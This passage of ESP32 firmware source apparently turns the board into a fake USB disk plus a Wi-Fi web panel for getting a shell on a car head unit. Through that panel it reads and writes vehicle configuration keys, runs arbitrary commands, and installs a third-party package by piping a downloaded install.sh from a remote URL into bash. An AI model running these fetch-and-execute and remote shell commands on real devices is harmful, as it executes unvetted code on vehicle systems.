 for(let p=s;p<s+WIN&&p<n;p++) h+=a2RowHTML(p);
 if(!n) h='<div class="empty2">没有匹配的配置项</div>';
 $("win2").style.top=(s*RH)+"px";
 $("win2").innerHTML=h;
 $("sp2").style.height=(n*RH)+"px";
 a2Info();
}
function a2UpdRow(k){
 const p=A2.pos[k];
 if(p===undefined||p<A2.start||p>=A2.start+WIN) return;
 const el=$("win2").querySelector('.arow[data-i="'+p+'"]');
 if(!el) return;
 const v=a2Val(k),e=el.querySelector(".avv");
 e.textContent=v.t;e.className="avv"+(v.un?" un":"");
 a2Info();
}
function a2Mark(k,on){
 if(on) A2.loading[k]=1; else delete A2.loading[k];
 a2UpdRow(k);
}
function a2Set(s,err){const e=$("st2");e.textContent=s;e.style.color=err?"#f77":"#fa6";}
function a2Show(){
 a2Render();
 const n=A2.view.length;
 a2Set(n?("当前显示第 "+(A2.start+1)+"–"+Math.min(n,A2.start+WIN)+" 项（筛选后 "+n+" 项），仅在本页签刷新当前 20 条…"):"筛选结果为空",!n);
 a2Kick();
}
function a2Hide(){
 A2.pending=false;
 a2Set("已离开本页签，已停止刷新（重新进入后继续读取当前可视 20 条）");
}
function a2Kick(){
 if(curTab!==2) return;
 if(A2.pump){ A2.pending=true; return; }
 if(!a2Vis().some(x=>!has(A2.cache,x.k))){ a2Info(); return; }
 A2.pump=true;A2.pending=false;
 enqueue(()=>a2Pump());
}
async function a2Pump(){
 try{
  while(curTab===2){
   const vis=a2Vis();
   const miss=vis.filter(x=>!has(A2.cache,x.k));
   if(!miss.length) break;
   const mb=makeBatches(miss.map(x=>x.k));
   const curKeys={};
   vis.forEach(x=>{curKeys[x.k]=1;});
   const sendKeys=mb.bs[0].filter(k=>curKeys[k]&&!has(A2.cache,k));
   if(!sendKeys.length) continue;
   const cmd=mb.pre+sendKeys.join("|")+mb.suf;
   if(bytes(cmd)>480) throw new Error("批量命令超过 480 字节");
   sendKeys.forEach(k=>a2Mark(k,true));
   a2Set("正在读取当前窗口：本批 "+sendKeys.length+" 项（窗口待读 "+miss.length+" 项）…");
   let r;
   try{ r=await sendCmd(cmd); }
   catch(e){ a2Set("读取失败："+e.message,true); sendKeys.forEach(k=>a2Mark(k,false)); break; }
   const want={},hit={};sendKeys.forEach(k=>{want[k]=1;});
   for(const ln of r.out.split(/\r?\n/)){
    const i=ln.indexOf(",");if(i<=0) continue;
    const k=ln.slice(0,i).trim();
    if(want[k]){A2.cache[k]=ln.slice(i+1).replace(/\r$/,"");hit[k]=1;}
   }
   sendKeys.forEach(k=>{if(!hit[k]) A2.cache[k]=null;delete A2.loading[k];a2UpdRow(k);});
   a2Info();
  }
  if(curTab===2) a2Set("当前窗口已读取完毕（点「刷新当前 20 条」可强制重读，滑动后自动读取新进入窗口的项）");
 }catch(e){
  if(curTab===2) a2Set("读取异常："+e.message,true);
 }finally{
  A2.pump=false;
  if(A2.pending&&curTab===2){ A2.pending=false; a2Kick(); }
 }
}
function a2Refresh(){
 if(curTab!==2) return;
 a2Vis().forEach(x=>{ delete A2.cache[x.k]; delete A2.loading[x.k]; });
 a2Render();
 a2Set("已清除当前 20 条缓存，重新读取…");
 a2Kick();
}
(function(){
 const sc=$("sc2");let raf=0;
 sc.addEventListener("scroll",()=>{
  if(curTab!==2||raf) return;
  raf=requestAnimationFrame(()=>{
   raf=0;
   if(curTab!==2) return;
   const n=A2.view.length;
   const s=n?Math.max(0,Math.min(Math.max(0,n-WIN),Math.floor(sc.scrollTop/RH))):0;
   if(s!==A2.start){ a2Render(); a2Kick(); a2Info(); }
  });
 });
})();
async function readKeys(keys){
 const mb=makeBatches(keys);let done=0,found=0,bdirty=false;
 for(const b of mb.bs){
  st("读取中 "+done+"/"+mb.bs.length+" 批，已取得 "+found+" 项…");
  const r=await sendCmd(mb.pre+b.join("|")+mb.suf);
  const want={},hit={};
  b.forEach(k=>{want[k]=1;});
  for(const ln of r.out.split(/\r?\n/)){
   const i=ln.indexOf(",");
   if(i<=0) continue;
   const k=ln.slice(0,i).trim();
   if(want[k]){V[k]=ln.slice(i+1).replace(/\r$/,"");hit[k]=1;found++;if(!has(B,k)){B[k]=V[k];bdirty=true;}upd(k);}
  }
  if(bdirty){saveB();bdirty=false;}
  b.forEach(k=>{if(!hit[k]){V[k]=null;upd(k);}});
  done++;
 }
 return found;
}
function readAll(){
 if(reading||restoring) return;
 reading=true;$("ra").disabled=true;$("rball").disabled=true;$("list").style.opacity="0.6";$("list").style.pointerEvents="none";
 enqueue(async()=>{
  try{ const f=await readKeys(CFG.map(x=>x[0])); st("读取完成：取得 "+f+" / "+N+" 项当前值"); }
  catch(e){ st("读取中断："+e.message+"（已读到的项保留显示）",true); }
  finally{ reading=false;$("ra").disabled=false;$("rball").disabled=false;$("list").style.opacity="";$("list").style.pointerEvents="";updChgCnt();if($("oc").checked) filt(); }
 });
}
function readOne(k){
 if(busyK[k]||reading||restoring) return;
 busyK[k]=1;upd(k);
 enqueue(async()=>{
  try{ st("读取 "+k+" …"); const r=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'"); const p=pick(r.out,k); if(p.ok&&!has(B,k)){B[k]=p.val;saveB();} V[k]=p.ok?p.val:null; upd(k); st(p.ok?"已读取 "+k+" = "+p.val+(isChanged(k)?"（与初读值不同，已改）":""):"车机无此项："+k,!p.ok); }
  catch(e){ st("读取失败 "+k+"："+e.message,true); }
  finally{ delete busyK[k];upd(k); }
 });
}
function sq(s){return "'"+String(s).replace(/'/g,"'\\''")+"'";}
async function doWrite(k,val){
 if(!has(B,k)){
  try{
   st("先读取 "+k+" 当前值作为初读值…");
   const r0=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'");
   const p0=pick(r0.out,k);
   if(p0.ok){B[k]=p0.val;saveB();V[k]=p0.val;upd(k);}
  }catch(e){}
 }
 st("正在写入 "+k+" = "+val+" …");
 const cmd="/usr/local/bin/sdv "+sq(k)+" "+sq(val)+";echo RC=$?";
 const r=await sendCmd(cmd);
 const m=r.out.match(/(?:^|\n)RC=(\d+)/);
 if(!m||m[1]!=="0"){st("写入失败 "+k+"：rc="+(m?m[1]:"?")+" "+(r.out||"").trim(),true);return false;}
 st("sdv 返回 0，正在回读 "+k+" …");
 const rr=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'");
 const p=pick(rr.out,k);
 if(!p.ok){V[k]=null;upd(k);st("已执行写入，但 ldvs 回读不到 "+k+"（车机可能无此项或已还原）",true);return false;}
 V[k]=p.val;upd(k);
 if(p.val.trim().toLowerCase()===val.trim().toLowerCase()){st("已写入并回读确认："+k+" = "+p.val+(isChanged(k)?"（已改，可还原）":""));return true;}
 st("已写入，但回读值为 "+p.val+"（与目标 "+val+" 不同，可能被车机自动还原）",true);
 return true;
}
function writeKey(k,val){
 const it=itemBy[k];if(!it||busyK[k]||reading||restoring) return;
 if(it[1]===1){val=val==="true"?"true":"false";}
 else{
  val=String(val==null?"":val);
  if(val.length===0){st("sdv 不支持写入空值",true);return;}
  if(/[\r\n\u0000]/.test(val)){st("值不能包含换行或控制字符",true);return;}
 }
 const cmd="/usr/local/bin/sdv "+sq(k)+" "+sq(val)+";echo RC=$?";
 if(bytes(cmd)>470){st("值太长：完整命令 "+bytes(cmd)+" 字节，超过 470 字节上限（/cmd 通道限 480 字节）",true);return;}
 busyK[k]=1;upd(k);
 enqueue(async()=>{
  try{ await doWrite(k,val); }
  catch(e){ st("写入异常 "+k+"："+e.message,true); }
  finally{ delete busyK[k];upd(k); }
 });
}
function restoreAll(){
 if(reading||restoring) return;
 const ks=CFG.map(x=>x[0]).filter(k=>isChanged(k));
 if(!ks.length){ st("当前没有已改项可还原"); return; }
 if(!confirm("确认还原 "+ks.length+" 项已改配置？\n\n将逐项用 sdv 写回初读值并回读校验，每项约 2 秒。")) return;
 restoring=true;
 $("rball").disabled=true;$("ra").disabled=true;
 $("list").style.opacity="0.6";$("list").style.pointerEvents="none";
 enqueue(async()=>{
  let ok=0,fail=0;
  try{
   for(const k of ks){
    if(!isChanged(k)) continue;
    busyK[k]=1;upd(k);
    try{
     st("还原中 ("+(ok+fail+1)+"/"+ks.length+")："+k+" …");
     const r=await doWrite(k,B[k]);
     if(r) ok++; else fail++;
    }catch(e){ fail++; st("还原异常 "+k+"："+e.message,true); }
    finally{ delete busyK[k];upd(k); }
   }
  }finally{
   restoring=false;$("rball").disabled=false;$("ra").disabled=false;
   $("list").style.opacity="";$("list").style.pointerEvents="";
   updChgCnt();if($("oc").checked) filt();
   st("还原完成：成功 "+ok+" 项，失败 "+fail+" 项"+(fail?"（失败项仍保留为已改）":""),fail>0);
  }
 });
}
$("list").addEventListener("click",e=>{
 const b=e.target.closest("button");if(!b) return;
 const row=b.closest(".row"),k=row.dataset.k,a=b.dataset.a;
 if(a==="rd"){readOne(k);return;}
 if(a==="rs"){if(has(B,k)) writeKey(k,B[k]);return;}
 if(a==="on"||a==="off"){
  const val=a==="on"?"true":"false";
  const cur=(V[k]||"").trim().toLowerCase();
  if(V[k]!=null&&cur===val){st(k+" 已经是 "+val);return;}
  writeKey(k,val);return;
 }
 if(a==="set"){writeKey(k,row.querySelector('[data-a="in"]').value);}
});
$("list").addEventListener("keydown",e=>{
 if(e.key!=="Enter") return;
 const inp=e.target.closest('[data-a="in"]');if(!inp) return;
 e.preventDefault();
 writeKey(inp.closest(".row").dataset.k,inp.value);
});
function shellRun(){
 const c=$("sh").value;if(!c) return;
 const o=$("o");o.textContent="pending...";
 enqueue(async()=>{
  try{ const r=await sendCmd(c); o.textContent="RC="+r.rc+"\n"+r.out; }
  catch(e){ o.textContent="error: "+e.message; }
 });
}
$("sh").addEventListener("keydown",e=>{if(e.key==="Enter")shellRun();});
function pbShowLog(out){
 $("pblog").textContent=(out&&out.trim().length>0)?out:"(日志为空 / 尚未生成)";
}
function pbLog(){
 enqueue(async()=>{
  $("pbst").textContent="正在读取 /tmp/pb.log …";
  try{ const r=await sendCmd("tail -c 4000 /tmp/pb.log"); pbShowLog(r.out); $("pbst").textContent="日志已刷新 "+new Date().toLocaleTimeString(); }
  catch(e){ $("pbst").textContent="读取失败："+e.message; }
 });
}
function installPlaidBox(){
 if(!confirm("确认安装 PlaidBox？\n\n将在车机上后台执行在线安装脚本（https://plaidbox.lolis.in/install.sh），安装/重激活后约几秒生效。")) return;
 const btn=$("pbi");if(btn.disabled) return;
 btn.disabled=true;
 enqueue(async()=>{
  $("pbst").textContent="正在发送安装命令…";
  try{
   const cmd="nohup sh -c 'curl -fsSL https://plaidbox.lolis.in/install.sh | bash > /tmp/pb.log 2>&1' >/dev/null 2>&1 & echo started";
   const r=await sendCmd(cmd);
   $("pbst").textContent="安装命令已启动（"+r.out.trim()+"）；需要查看进度请点「刷新安装日志」";
  }catch(e){ $("pbst").textContent="发送失败："+e.message; }
  finally{ btn.disabled=false; }
 });
}
function fixHdr(){document.documentElement.style.setProperty("--hh",$("hdr").offsetHeight+"px");}
window.addEventListener("resize",fixHdr);
if(window.ResizeObserver) new ResizeObserver(fixHdr).observe($("hdr"));
build();
a2Init();
a2Render();
fixHdr();
</script></body></html>)HTML";

static void sendUiChunked(const char *p) {
  size_t n = strlen(p);
  while (n > 0) {
    size_t c = n > 4096 ? 4096 : n;
    server.sendContent(p, c);
    p += c;
    n -= c;
    delay(0);
  }
}

static void handleUi() {
  server.setContentLength(CONTENT_LENGTH_UNKNOWN);
  server.send(200, "text/html", "");
  sendUiChunked(UI_TOP);
  sendUiChunked(UI_CFG_JSON);
  sendUiChunked(";\nconst ALLM=");
  sendUiChunked(UI_ALL_MODS);
  sendUiChunked(";\nconst ALLROWS=");
  sendUiChunked(UI_ALL_ROWS_JS);
  sendUiChunked(UI_BOTTOM);
  server.sendContent("");
}

static void handleReset() {
  portENTER_CRITICAL(&g_mux);
  g_reads = 0;
  g_writes = 0;
  g_first_read_lba = 0xffffffffu;
  g_read_sector0 = false;
  g_read_label = false;
  g_read_mda = false;
  g_read_other = false;
  g_startstop = false;
  g_ev_head = 0;
  g_ev_count = 0;
  portEXIT_CRITICAL(&g_mux);
  server.send(200, "text/plain", "reset\n");
}

// ------------------------- setup / loop -------------------------

void setup() {
  g_agent_len = strlen(AGENT_SCRIPT);
  if (g_agent_len > AGENT_MAX) g_agent_len = AGENT_MAX;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  g_cmd_sector[0] = '\n';
  memset(g_out, 0, sizeof(g_out));
  memset(g_stat, 0, sizeof(g_stat));

  MSC.vendorID("ESP32");
  MSC.productID("LVM2-PV-Debug");
  MSC.productRevision("1.0");
  MSC.onRead(msc_read);
  MSC.onWrite(msc_write);
  MSC.onStartStop(msc_start_stop);
  MSC.mediaPresent(true);
  MSC.isWritable(true);
  MSC.begin(BLOCK_COUNT, SECTOR_SIZE);   // stores geometry; must precede USB.begin()
  USB.begin();

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);

  server.on("/", handleRoot);
  server.on("/events", handleEvents);
  server.on("/cmd", handleCmd);
  server.on("/out", handleOut);
  server.on("/ui", handleUi);
  server.on("/reset", handleReset);
  server.onNotFound([]() { server.send(404, "text/plain", "not found\n"); });
  server.begin();
}

void loop() {
  server.handleClient();
  delay(2);
}
